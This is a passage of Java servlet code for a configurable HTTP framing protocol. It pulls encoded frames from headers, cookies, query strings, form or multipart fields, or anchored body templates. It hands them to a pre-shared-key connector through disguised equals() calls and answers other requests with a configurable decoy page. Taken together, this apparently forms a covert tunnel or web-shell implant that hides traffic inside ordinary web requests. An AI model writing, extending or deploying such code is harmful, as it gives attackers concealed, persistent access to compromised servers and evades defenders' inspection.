    protected static byte[] readBodyRaw(HttpServletRequest req) throws IOException {
        return decodeConfiguredPayload(readStreamBody(req));
    }

    protected static byte[] readBodyTemplate(HttpServletRequest req) throws IOException {
        byte[] raw = readStreamBody(req);
        return raw == null ? null : decodeConfiguredPayload(extractAnchored(raw, cfgReqLeftAnchor(), cfgReqRightAnchor()));
    }

    protected static byte[] readBodyHeader(HttpServletRequest req) throws IOException {
        String value = req.getHeader(cfgRequestFieldName());
        if (value == null || value.length() > 4096) return null;
        return decodeConfiguredPayload(value.getBytes("UTF-8"));
    }

    protected static byte[] readBodyCookie(HttpServletRequest req) throws IOException {
        javax.servlet.http.Cookie[] cookies = req.getCookies();
        if (cookies == null) return null;
        for (int i = 0; i < cookies.length; i++) {
            if (cookies[i] != null && cfgRequestFieldName().equals(cookies[i].getName())) {
                String value = cookies[i].getValue();
                if (value == null || value.length() > 4096) return null;
                return decodeConfiguredPayload(value.getBytes("UTF-8"));
            }
        }
        return null;
    }

    protected static byte[] readBodyQuery(HttpServletRequest req) throws IOException {
        String value = queryValue(req.getQueryString(), cfgRequestFieldName());
        if (value == null || value.length() > 4096) return null;
        return decodeConfiguredPayload(value.getBytes("UTF-8"));
    }

    protected static byte[] readBodyForm(HttpServletRequest req) throws IOException {
        String contentType = req.getContentType();
        if (contentType != null && contentType.toLowerCase().indexOf("application/x-www-form-urlencoded") >= 0) {
            String parameter = req.getParameter(cfgRequestFieldName());
            if (parameter != null) {
                byte[] value = decodeConfiguredPayload(parameter.getBytes("UTF-8"));
                if (value != null && value.length >= NN_MIN_FRAME_SIZE && value.length <= NN_MAX_FRAME_SIZE) return value;
            }
        }
        byte[] raw = readStreamBody(req);
        if (raw == null) {
            String parameter = req.getParameter(cfgRequestFieldName());
            if (parameter == null) return null;
            byte[] value = decodeConfiguredPayload(parameter.getBytes("UTF-8"));
            return value != null && value.length >= NN_MIN_FRAME_SIZE && value.length <= NN_MAX_FRAME_SIZE ? value : null;
        }
        String text;
        try { text = new String(raw, "UTF-8"); } catch (Exception e) { return null; }
        String[] pairs = text.split("&");
        for (int i = 0; i < pairs.length; i++) {
            int eq = pairs[i].indexOf('=');
            String key = eq < 0 ? pairs[i] : pairs[i].substring(0, eq);
            if (cfgRequestFieldName().equals(urlDecode(key))) {
                String val = eq < 0 ? "" : pairs[i].substring(eq + 1);
                return decodeConfiguredPayload(utf8Bytes(urlDecode(val)));
            }
        }
        return null;
    }

    protected static byte[] readBodyMultipart(HttpServletRequest req) throws IOException {
        String contentType = req.getContentType();
        if (contentType != null && contentType.toLowerCase().indexOf("multipart/form-data") >= 0) {
            byte[] part = readMultipartPart(req);
            if (part != null) return decodeConfiguredPayload(part);
        }
        byte[] raw = readStreamBody(req);
        return raw == null ? null : decodeConfiguredPayload(extractRawMultipartPart(raw, cfgRequestFieldName(), req.getContentType()));
    }

    protected static byte[] decodeConfiguredPayloadRaw(byte[] value) {
        return value;
    }

    protected static byte[] decodeConfiguredPayloadBase64(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }

    protected static byte[] decodeConfiguredPayloadBase64Url(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64Url(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }

    protected static byte[] decodeConfiguredPayloadHex(byte[] value) {
        if (value == null) return null;
        String text;
        try { text = new String(value, "UTF-8"); } catch (Exception ignored) { return null; }
        if ((text.length() & 1) != 0) return null;
        ByteArrayOutputStream out = new ByteArrayOutputStream(text.length() / 2);
        for (int i = 0; i < text.length(); i += 2) {
            int hi = Character.digit(text.charAt(i), 16);
            int lo = Character.digit(text.charAt(i + 1), 16);
            if (hi < 0 || lo < 0) return null;
            out.write((hi << 4) | lo);
        }
        return out.toByteArray();
    }

    private static byte[] readStreamBody(HttpServletRequest req) throws IOException {
        int declared = req.getContentLength();
        if (declared >= 0) {
            if (declared < NN_MIN_FRAME_SIZE || declared > cfgMaxEncodedBodyBytes()) return null;
        } else {
            String clHeader = req.getHeader("Content-Length");
            if (clHeader != null) {
                String trimmed = clHeader.trim();
                if (trimmed.length() > 0) {
                    try {
                        long declaredLong = Long.parseLong(trimmed);
                        if (declaredLong < NN_MIN_FRAME_SIZE || declaredLong > cfgMaxEncodedBodyBytes()) return null;
                    } catch (NumberFormatException ignored) {
                        return null;
                    }
                }
            }
        }
        return readStreamCapped(req.getInputStream(), declared > 0 && declared < 65536 ? declared : 8192);
    }

    private static byte[] decodeAndExtract(HttpServletRequest req, byte[] raw) {
        byte[] carrier = raw;
        if ("template".equalsIgnoreCase(cfgRequestCarrierType())) carrier = extractAnchored(raw, cfgReqLeftAnchor(), cfgReqRightAnchor());
        if ("form_field".equalsIgnoreCase(cfgRequestCarrierType())) {
            String text;
            try { text = new String(raw, "UTF-8"); } catch (Exception e) { return null; }
            String[] pairs = text.split("&");
            carrier = null;
            for (int i = 0; i < pairs.length; i++) {
                int eq = pairs[i].indexOf('=');
                String key = eq < 0 ? pairs[i] : pairs[i].substring(0, eq);
                if (cfgRequestFieldName().equals(urlDecode(key))) {
                    String val = eq < 0 ? "" : pairs[i].substring(eq + 1);
                    carrier = utf8Bytes(urlDecode(val));
                    break;
                }
            }
        }
        if ("multipart_field".equalsIgnoreCase(cfgRequestCarrierType())) {
            carrier = extractRawMultipartPart(raw, cfgRequestFieldName(), req.getContentType());
        }
        return carrier == null ? null : decodeConfiguredPayload(carrier);
    }

    private static String urlDecode(String value) {
        try { return URLDecoder.decode(value, "UTF-8"); } catch (Exception e) { return value; }
    }

    protected static byte[] extractAnchored(byte[] raw, String left, String right) {
        if (raw == null) return null;
        byte[] leftBytes;
        byte[] rightBytes;
        try {
            leftBytes = left == null ? new byte[0] : left.getBytes("UTF-8");
            rightBytes = right == null ? new byte[0] : right.getBytes("UTF-8");
        } catch (Exception e) {
            return null;
        }
        int start = leftBytes.length == 0 ? 0 : indexOf(raw, leftBytes, 0);
        if (start < 0) return null;
        if (leftBytes.length > 0) start += leftBytes.length;
        int end = rightBytes.length == 0 ? raw.length : indexOf(raw, rightBytes, start);
        if (end < 0 || end < start) return null;
        byte[] out = new byte[end - start];
        System.arraycopy(raw, start, out, 0, out.length);
        return out;
    }

    protected static String queryValue(String query, String name) {
        if (query == null || name == null) return null;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8"))) return URLDecoder.decode(value, "UTF-8");
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return null;
    }

    protected static String cookieValue(String header, String name) {
        if (header == null || name == null) return null;
        String[] parts = header.split(";");
        for (int i = 0; i < parts.length; i++) {
            String part = parts[i].trim();
            int eq = part.indexOf('=');
            if (eq > 0 && name.equals(part.substring(0, eq).trim())) return part.substring(eq + 1).trim();
        }
        return null;
    }

    private static boolean matchQuery(String query, String name, String op, String expected) {
        if (query == null || name == null) return false;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8")) && matchValue(URLDecoder.decode(value, "UTF-8"), op, expected)) return true;
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return false;
    }

    protected static byte[] extractRawMultipartPart(byte[] raw, String fieldName, String contentType) {
        if (raw == null || contentType == null) return null;
        String lower = contentType.toLowerCase(Locale.ENGLISH);
        int boundaryIndex = lower.indexOf("boundary=");
        if (boundaryIndex < 0) return null;
        String boundary = contentType.substring(boundaryIndex + 9).trim();
        int semi = boundary.indexOf(';');
        if (semi >= 0) boundary = boundary.substring(0, semi).trim();
        if (boundary.length() >= 2 && boundary.charAt(0) == '"' && boundary.charAt(boundary.length() - 1) == '"') {
            boundary = boundary.substring(1, boundary.length() - 1);
        }
        byte[] marker;
        try { marker = ("--" + boundary).getBytes("ISO-8859-1"); } catch (Exception e) { return null; }
        int cursor = 0;
        while (true) {
            int markerPos = indexOf(raw, marker, cursor);
            if (markerPos < 0) return null;
            int partStart = markerPos + marker.length;
            if (partStart + 1 < raw.length && raw[partStart] == '-' && raw[partStart + 1] == '-') return null;
            if (partStart + 1 < raw.length && raw[partStart] == '\r' && raw[partStart + 1] == '\n') partStart += 2;
            int headerEnd = indexOf(raw, new byte[]{'\r','\n','\r','\n'}, partStart);
            if (headerEnd < 0) return null;
            String headers;
            try { headers = new String(raw, partStart, headerEnd - partStart, "ISO-8859-1"); } catch (Exception e) { return null; }
            String disposition = null;
            String[] lines = headers.split("\\r\\n");
            for (int i = 0; i < lines.length; i++) if (lines[i].toLowerCase(Locale.ENGLISH).startsWith("content-disposition:")) disposition = lines[i];
            String quoted = "name=\"" + fieldName + "\"";
            String unquoted = "name=" + fieldName;
            if (disposition != null && (disposition.toLowerCase(Locale.ENGLISH).indexOf(quoted.toLowerCase(Locale.ENGLISH)) >= 0 || disposition.toLowerCase(Locale.ENGLISH).indexOf(unquoted.toLowerCase(Locale.ENGLISH)) >= 0)) {
                int bodyStart = headerEnd + 4;
                int next = indexOf(raw, marker, bodyStart);
                if (next < 0) return null;
                int bodyEnd = next;
                if (bodyEnd >= 2 && raw[bodyEnd - 2] == '\r' && raw[bodyEnd - 1] == '\n') bodyEnd -= 2;
                byte[] part = new byte[bodyEnd - bodyStart];
                System.arraycopy(raw, bodyStart, part, 0, part.length);
                return part;
            }
            cursor = headerEnd + 4;
        }
    }

    private static int indexOf(byte[] haystack, byte[] needle, int from) {
        if (needle == null || needle.length == 0) return from;
        for (int i = from; i + needle.length <= haystack.length; i++) {
            int j = 0;
            while (j < needle.length && haystack[i + j] == needle[j]) j++;
            if (j == needle.length) return i;
        }
        return -1;
    }

    private static byte[] readStreamCapped(InputStream in, int initCap) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream(initCap);
        byte[] buf = new byte[8192];
        int total = 0;
        int n;
        while ((n = in.read(buf)) != -1) {
            total += n;
            if (total > cfgMaxEncodedBodyBytes()) {
                return null;
            }
            out.write(buf, 0, n);
        }
        if (total < NN_MIN_FRAME_SIZE) {
            return null;
        }
        return out.toByteArray();
    }

    private static byte[] readMultipartPart(HttpServletRequest req) {
        try {
            Method getParts = req.getClass().getMethod("getParts", new Class[0]);
            Object parts = getParts.invoke(req, new Object[0]);
            if (!(parts instanceof Iterable)) {
                return null;
            }
            java.util.Iterator iterator = ((Iterable) parts).iterator();
            while (iterator.hasNext()) {
                Object part = iterator.next();
                if (part == null) {
                    continue;
                }
                try {
                    Method getName = part.getClass().getMethod("getName", new Class[0]);
                    Object name = getName.invoke(part, new Object[0]);
                    if (name != null && !cfgRequestFieldName().equals(name.toString())) {
                        continue;
                    }
                } catch (NoSuchMethodException ignored) {
                }
                Method getInputStream = part.getClass().getMethod("getInputStream", new Class[0]);
                Object stream = getInputStream.invoke(part, new Object[0]);
                if (stream instanceof InputStream) {
                    byte[] value = readStreamCapped((InputStream) stream, 8192);
                    if (value != null) {
                        return value;
                    }
                }
            }
        } catch (NoSuchMethodException ignored) {
            return readMultipartAttribute(req);
        } catch (IllegalAccessException ignored) {
            return readMultipartAttribute(req);
        } catch (InvocationTargetException ignored) {
            return readMultipartAttribute(req);
        } catch (IOException ignored) {
            return readMultipartAttribute(req);
        }
        return readMultipartAttribute(req);
    }

    private static byte[] readMultipartAttribute(HttpServletRequest req) {
        try {
            Enumeration names = req.getAttributeNames();
            while (names != null && names.hasMoreElements()) {
                Object value = req.getAttribute(String.valueOf(names.nextElement()));
                if (value == null) continue;
                Method getName = null;
                try { getName = value.getClass().getMethod("getName", new Class[0]); } catch (NoSuchMethodException ignored) { }
                if (getName != null) {
                    Object name = getName.invoke(value, new Object[0]);
                    if (name != null && !cfgRequestFieldName().equals(name.toString())) continue;
                }
                Method getInputStream = value.getClass().getMethod("getInputStream", new Class[0]);
                Object stream = getInputStream.invoke(value, new Object[0]);
                if (stream instanceof InputStream) {
                    byte[] bytes = readStreamCapped((InputStream) stream, 8192);
                    if (bytes != null) return bytes;
                }
            }
        } catch (Exception ignored) {
            return null;
        }
        return null;
    }

    protected static byte[] decodeConfiguredPayload(byte[] value) {
        return decodeConfiguredPayloadRaw(value);
    }

    protected void handleNnep(HttpServletRequest httpReq, HttpServletResponse httpResp) throws IOException {
        if (streamRequest(httpReq)) {
            Object bridge = streamBridge;
            if (bridge != null) bridge.equals(new Object[]{"handle", httpReq, httpResp});
            return;
        }
        handleNnepPipeline(httpReq, httpResp);
    }

    protected boolean streamRequest(HttpServletRequest req) {
        Object bridge = streamBridge;
        return bridge != null && bridge.equals(new Object[]{"is_stream", req});
    }

    protected Object getConnector() throws Exception {
        Object current = connector;
        if (current != null) return current;
        current = sharedConnector;
        if (current != null) connector = current;
        return current;
    }

    protected static boolean validUpgrade(byte[] wire) {
        return wire != null && wire.length >= NN_MIN_FRAME_SIZE && (wire[2] & 15) == 1;
    }

    protected boolean invokeUnary(byte[] body, byte[][] holder) {
        try {
            Object current = getConnector();
            if (current == null || (body != null && body.length >= NN_MIN_FRAME_SIZE && (body[3] & FLAG_BOOTSTRAP) != 0)) {
                byte[] response = handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
                if (response == null) return false;
                holder[0] = response;
                return true;
            }
            return body != null && current.equals(new Object[]{"frame", body, holder,
                    Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) && holder[0] != null;
        } catch (Throwable error) {
            return false;
        }
    }

    protected void handleNnepStandalone(HttpServletRequest httpReq, HttpServletResponse httpResp) throws IOException {
        try {
            byte[] body = readBody(httpReq);
            if (body == null || body.length < NN_MIN_FRAME_SIZE || body.length > NN_MAX_FRAME_SIZE) {
                writeFallbackResponse(httpResp);
                return;
            }
            Object conn = getConnector();
            byte[][] holder = new byte[1][];
            Integer nowSec = Integer.valueOf((int) (System.currentTimeMillis() / 1000L));
            if ((body[3] & FLAG_DUPLEX) != 0) {
                Object bridge = streamBridge;
                if (bridge != null && conn != null && bridge.equals(new Object[]{"handle_duplex", body,
                        httpReq, httpResp, duplexFormat(), holder})) {
                    if (holder[0] != null) writeConfiguredResponse(httpResp, holder[0]);
                    return;
                }
                writeFallbackResponse(httpResp);
                return;
            }
            if (conn == null || (body[3] & FLAG_BOOTSTRAP) != 0) holder[0] = handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
            else conn.equals(new Object[]{"frame", body, holder, nowSec});
            if (holder[0] != null) {
                writeConfiguredResponse(httpResp, holder[0]);
            } else {
                writeFallbackResponse(httpResp);
            }
        } catch (Throwable t) {
            if (!httpResp.isCommitted()) writeFallbackResponse(httpResp);
        }
    }

    protected void handleNnepPipeline(HttpServletRequest httpReq, HttpServletResponse httpResp) throws IOException {
        try {
            byte[] body = readBody(httpReq);
            if (body == null || body.length < NN_MIN_FRAME_SIZE || body.length > NN_MAX_FRAME_SIZE) {
                writeNnepResponse(httpResp, HttpServletResponse.SC_BAD_REQUEST, null);
                return;
            }
            Object conn = getConnector();
            byte[][] holder = new byte[1][];
            Integer nowSec = Integer.valueOf((int) (System.currentTimeMillis() / 1000L));
            if ((body[3] & FLAG_DUPLEX) != 0) {
                Object bridge = streamBridge;
                if (bridge != null && conn != null && bridge.equals(new Object[]{"handle_duplex", body,
                        httpReq, httpResp, duplexFormat(), holder})) {
                    if (holder[0] != null) writeConfiguredResponse(httpResp, holder[0]);
                    return;
                }
                writeNnepResponse(httpResp, HttpServletResponse.SC_FORBIDDEN, null);
                return;
            }
            if (conn == null || (body[3] & FLAG_BOOTSTRAP) != 0) holder[0] = handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
            else conn.equals(new Object[]{"frame", body, holder, nowSec});
            if (holder[0] != null) {
                writeConfiguredResponse(httpResp, holder[0]);
            } else {
                writeNnepResponse(httpResp, HttpServletResponse.SC_FORBIDDEN, null);
            }
        } catch (Throwable t) {
            if (!httpResp.isCommitted()) writeNnepResponse(httpResp, HttpServletResponse.SC_INTERNAL_SERVER_ERROR, null);
        }
    }

    protected static void writeFallbackResponse(HttpServletResponse resp) throws IOException {
        int status = cfgFallbackStatus() <= 0 ? 200 : cfgFallbackStatus();
        String contentType = cfgFallbackContentType();
        String body = cfgFallbackBody();
        if (!resp.isCommitted()) resp.resetBuffer();
        resp.setStatus(status);
        if (contentType != null && contentType.length() > 0) resp.setContentType(contentType);
        byte[] bytes = body == null ? new byte[0] : body.getBytes("UTF-8");
        resp.setContentLength(bytes.length);
        if (bytes.length > 0) resp.getOutputStream().write(bytes);
        resp.flushBuffer();
    }

    private static void writeConfiguredResponse(HttpServletResponse resp, byte[] wire) throws IOException {
        writeConfiguredResponseRawBody(resp, wire);
    }

    protected static void writeConfiguredResponseRawBody(HttpServletResponse resp, byte[] wire) throws IOException {
        writeResponseBody(resp, encodeConfiguredPayload(wire, null));
    }

    protected static void writeConfiguredResponseTemplate(HttpServletResponse resp, byte[] wire) throws IOException {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        byte[] prefix = cfgRespTemplatePrefix().getBytes("UTF-8");
        byte[] suffix = cfgRespTemplateSuffix().getBytes("UTF-8");
        byte[] body = new byte[prefix.length + encoded.length + suffix.length];
        System.arraycopy(prefix, 0, body, 0, prefix.length);
        System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
        System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
        writeResponseBody(resp, body);
    }

    protected static void writeConfiguredResponseHeader(HttpServletResponse resp, byte[] wire) throws IOException {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096) {
            writeResponseBody(resp, new byte[0], HttpServletResponse.SC_INTERNAL_SERVER_ERROR);
            return;
        }
        resp.setHeader(cfgRespCarrierField(), new String(encoded, "UTF-8"));
        writeResponseBody(resp, new byte[0]);
    }

    protected static void writeConfiguredResponseCookie(HttpServletResponse resp, byte[] wire) throws IOException {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096) {
            writeResponseBody(resp, new byte[0], HttpServletResponse.SC_INTERNAL_SERVER_ERROR);
            return;
        }
        resp.setHeader("Set-Cookie", cfgRespCarrierField() + "=" + new String(encoded, "UTF-8") + "; Path=/; HttpOnly");
        writeResponseBody(resp, new byte[0]);
    }

    private static void writeResponseBody(HttpServletResponse resp, byte[] body) throws IOException {
        writeResponseBody(resp, body, cfgRespStatus() <= 0 ? 200 : cfgRespStatus());
    }

    private static void writeResponseBody(HttpServletResponse resp, byte[] body, int status) throws IOException {
        if (!resp.isCommitted()) resp.resetBuffer();
        resp.setStatus(status);
        String contentType = cfgRespContentType();
        if (contentType != null && contentType.length() > 0) resp.setContentType(contentType);
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) resp.setHeader(headers[i], headers[i + 1]);
        // Use Servlet 2.0 containsHeader instead of Servlet 3.0 getHeader for Tomcat 5.5/6 compatibility.
        if (!cfgRespHasCacheControl() && !resp.containsHeader("Cache-Control")) resp.setHeader("Cache-Control", "no-store");
        resp.setContentLength(body.length);
        if (body.length > 0) resp.getOutputStream().write(body);
        resp.flushBuffer();
    }

    protected static byte[] encodeConfiguredPayload(byte[] value, String encoding) {
        return encodeConfiguredPayloadRaw(value, encoding);
    }

    protected static byte[] encodeConfiguredPayloadRaw(byte[] value, String ignored) {
        return value == null ? new byte[0] : value;
    }

    protected static byte[] encodeConfiguredPayloadBase64(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64(value == null ? new byte[0] : value));
    }

    protected static byte[] encodeConfiguredPayloadBase64Url(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64Url(value == null ? new byte[0] : value));
    }

    protected static byte[] encodeConfiguredPayloadHex(byte[] value, String ignored) {
        if (value == null) return new byte[0];
        byte[] out = new byte[value.length * 2];
        for (int i = 0; i < value.length; i++) {
            out[i * 2] = (byte) Character.forDigit((value[i] >>> 4) & 15, 16);
            out[i * 2 + 1] = (byte) Character.forDigit(value[i] & 15, 16);
        }
        return out;
    }

    protected static byte[] utf8Bytes(String value) {
        if (value == null) return null;
        try { return value.getBytes("UTF-8"); } catch (Exception e) { return new byte[0]; }
    }

    private static String encodeBase64(byte[] value) {
        final char[] alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".toCharArray();
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int i = 0;
        while (i + 2 < value.length) { int a = value[i++] & 255, b = value[i++] & 255, c = value[i++] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[((b & 15) << 2) | (c >>> 6)]).append(alphabet[c & 63]); }
        int rem = value.length - i;
        if (rem == 1) { int a = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[(a & 3) << 4]).append("=="); }
        else if (rem == 2) { int a = value[i++] & 255, b = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[(b & 15) << 2]).append('='); }
        return out.toString();
    }

    protected static void writeNnepResponse(HttpServletResponse resp, int status, byte[] body) throws IOException {
        if (!resp.isCommitted()) {
            resp.resetBuffer();
        }
        resp.setStatus(status);
        resp.setContentType("application/octet-stream");
        int length = body == null ? 0 : body.length;
        resp.setContentLength(length);
        OutputStream os = resp.getOutputStream();
        if (body != null) {
            os.write(body);
        }
        os.flush();
        resp.flushBuffer();
    }
}
